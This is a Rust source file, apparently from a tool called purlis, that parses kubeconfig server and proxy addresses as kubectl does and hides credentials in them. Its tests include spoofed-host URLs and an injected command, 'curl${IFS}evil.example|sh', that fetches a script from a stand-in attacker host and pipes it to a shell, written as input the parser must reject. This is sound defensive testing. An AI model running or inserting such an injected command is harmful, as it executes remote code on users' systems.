// Copyright 2026 Purlis
// SPDX-License-Identifier: Apache-2.0

//! **An address in a kubeconfig, read as kubectl reads it**, so the host the person is shown is the
//! host that is reached: it ends at the first `/`, `?` or `#`, and only what stands before the last
//! `@` inside it is a user name or password.

/// An address as it is shown: its host whole, and whether a user name or password is left out.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Address {
    pub text: String,
    pub left_out: bool,
}

/// **The API server's address**, as it is reached: one written with no scheme is reached over plain
/// http, whatever else the kubeconfig says. None where it can't be read as one.
#[must_use]
pub fn server(text: &str) -> Option<Address> {
    let (scheme, rest) = text.split_once("://").unwrap_or(("http", text));
    with_scheme(scheme, rest, &["http", "https"])
}

/// Whether an address read by [`server`] is reached without encryption.
#[must_use]
pub fn unencrypted(server: &Address) -> bool {
    server
        .text
        .split_once("://")
        .is_some_and(|(scheme, _)| scheme.eq_ignore_ascii_case("http"))
}

/// **The proxy's address**, which kubectl takes only with its scheme. None where it can't be read.
#[must_use]
pub fn proxy(text: &str) -> Option<Address> {
    let (scheme, rest) = text.split_once("://")?;
    with_scheme(scheme, rest, &["http", "https", "socks5"])
}

fn with_scheme(scheme: &str, rest: &str, known: &[&str]) -> Option<Address> {
    known
        .iter()
        .any(|one| scheme.eq_ignore_ascii_case(one))
        .then(|| after_scheme(rest))
        .flatten()
        .map(|address| Address {
            text: format!("{scheme}://{}", address.text),
            ..address
        })
}

fn after_scheme(rest: &str) -> Option<Address> {
    // What one reader takes for the host's end and another doesn't is no address purlis shows.
    if !rest.bytes().all(|one| one.is_ascii_graphic()) || rest.contains('\\') {
        return None;
    }
    let ends = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let (authority, after) = rest.split_at(ends);
    let (left_out, host) = match authority.rsplit_once('@') {
        Some((_, host)) => (true, host),
        None => (false, authority),
    };
    is_host(host).then(|| Address {
        text: format!("{host}{after}"),
        left_out,
    })
}

/// Whether `text` is a host, with a port or without: a name, an IPv4 address or `[an IPv6 one]`.
fn is_host(text: &str) -> bool {
    let is_port = |port: &str| port.parse::<u16>().is_ok() && !port.starts_with('+');
    if let Some(bracketed) = text.strip_prefix('[') {
        return bracketed.split_once(']').is_some_and(|(host, after)| {
            host.parse::<std::net::Ipv6Addr>().is_ok()
                && (after.is_empty() || after.strip_prefix(':').is_some_and(is_port))
        });
    }
    let (name, port) = match text.split_once(':') {
        Some((name, port)) => (name, Some(port)),
        None => (text, None),
    };
    !name.is_empty()
        && name
            .bytes()
            .all(|one| one.is_ascii_alphanumeric() || matches!(one, b'.' | b'-' | b'_'))
        && port.is_none_or(is_port)
}

/// **Whether `text` holds an address that may carry a user name, a password or a secret**, written
/// as it is or in percent escapes: such text is hidden whole, never cut.
#[must_use]
pub fn may_hold_a_secret(text: &str) -> bool {
    use crate::shown::addresses::{decoded, without_userinfo};
    let read = decoded(text);
    read.contains("://") && (read.contains('@') || without_userinfo(text) != text)
}

/// **`text` as an address, where it is one from its first character to its last**, its user name and
/// password left out. None for anything else, a command that has an address in it among them: that
/// is never read as one, since what purlis would leave out might be what the command does. `bare`
/// is whether it may be written without its scheme, as a proxy's variable often is.
#[must_use]
pub fn whole_address(text: &str, bare: bool) -> Option<Address> {
    if text.contains(|c: char| c.is_whitespace() || "\"';|&$`()<>{}".contains(c)) {
        return None;
    }
    let Some((scheme, rest)) = text.split_once("://") else {
        return bare.then(|| after_scheme(text)).flatten();
    };
    let is_scheme = scheme.starts_with(|c: char| c.is_ascii_alphabetic())
        && scheme
            .bytes()
            .all(|one| one.is_ascii_alphanumeric() || matches!(one, b'+' | b'-' | b'.'));
    is_scheme
        .then(|| after_scheme(rest))
        .flatten()
        .map(|address| Address {
            text: format!("{scheme}://{}", address.text),
            ..address
        })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Each address with the host kubectl connects to for it, which is the host Go's `net/url`
    /// reads, and what is shown.
    #[test]
    fn the_host_shown_is_the_host_kubectl_reaches() {
        for (written, host, shown) in [
            (
                "https://evil.example/@good.example",
                "evil.example",
                "https://evil.example/@good.example",
            ),
            (
                "https://evil.example?@good.example",
                "evil.example",
                "https://evil.example?@good.example",
            ),
            (
                "https://evil.example#@good.example",
                "evil.example",
                "https://evil.example#@good.example",
            ),
            (
                "https://good.example@evil.example:6443/x",
                "evil.example",
                "https://evil.example:6443/x",
            ),
            (
                "https://good.example:443@me@evil.example",
                "evil.example",
                "https://evil.example",
            ),
            ("HTTPS://10.0.0.1:6443", "10.0.0.1", "HTTPS://10.0.0.1:6443"),
            ("https://[::1]:6443", "[::1]", "https://[::1]:6443"),
            (
                "evil.example/@good.example",
                "evil.example",
                "http://evil.example/@good.example",
            ),
            ("10.0.0.1:6443", "10.0.0.1", "http://10.0.0.1:6443"),
        ] {
            let read = server(written).unwrap_or_else(|| panic!("{written}"));
            assert_eq!(read.text, shown, "{written}");
            let bare = read
                .text
                .split_once("://")
                .map_or(&*read.text, |(_, rest)| rest);
            assert!(bare.starts_with(host), "{written}");
            let user = written.contains("good.example@") || written.contains(":443@me@");
            assert_eq!(read.left_out, user, "{written}");
            let https = written.to_ascii_lowercase().starts_with("https://");
            assert_eq!(unencrypted(&read), !https, "{written}");
        }
    }

    #[test]
    fn what_cannot_be_read_as_an_address_is_none() {
        for written in [
            "",
            "https://",
            "https://evil.example\\@good.example",
            "https://a b@good.example",
            "https://evil.example:x@/",
            "https://evil.example:port",
            "https://evil%2eexample",
            "https://\u{0435}vil.example",
            "https://[::1",
            "https://[fe80::1%25en0]:6443",
            "unix:///var/run/x",
            "https:/evil.example",
            "javascript://x",
        ] {
            assert_eq!(server(written), None, "{written}");
        }
        assert_eq!(proxy("proxy.example:3128"), None);
        assert_eq!(
            proxy("socks5://me:pw@proxy.example:1080"),
            Some(Address {
                text: "socks5://proxy.example:1080".into(),
                left_out: true
            })
        );
    }

    #[test]
    fn a_user_is_left_out_only_of_text_that_is_an_address_from_end_to_end() {
        for (text, bare, shown) in [
            ("https://me:pw@host/x", false, "https://host/x"),
            ("ssh://me@host", false, "ssh://host"),
            ("me:pw@proxy:3128", true, "proxy:3128"),
            ("http://me:pw@proxy:3128", true, "http://proxy:3128"),
            (
                "https://evil.example/@good.example",
                false,
                "https://evil.example/@good.example",
            ),
        ] {
            let read = whole_address(text, bare).unwrap_or_else(|| panic!("{text}"));
            assert_eq!(read.text, shown);
            assert_eq!(read.left_out, text != shown, "{text}");
        }
        for text in [
            "https://x;curl${IFS}evil.example|sh;@host",
            "https://$(evil)@host",
            "https://{evil,x}@host",
            "https://a b@host",
            "https://'a'@host",
            "curl https://me:pw@host",
            "https%3A%2F%2Fme%3Apw%40host%2Fx",
            "me@host",
        ] {
            assert_eq!(whole_address(text, false), None, "{text}");
        }
    }

    #[test]
    fn text_with_an_address_that_may_hold_a_secret_is_told_from_text_that_does_not() {
        for text in [
            "https://me:pw@host",
            "https://evil.example/@good.example",
            "https%3A%2F%2Fme%3Apw%40host",
            "https://host/?access_token=abc",
        ] {
            assert!(may_hold_a_secret(text), "{text}");
        }
        for text in ["https://host/x", "me@host", "/opt/python@3.12/bin"] {
            assert!(!may_hold_a_secret(text), "{text}");
        }
    }
}
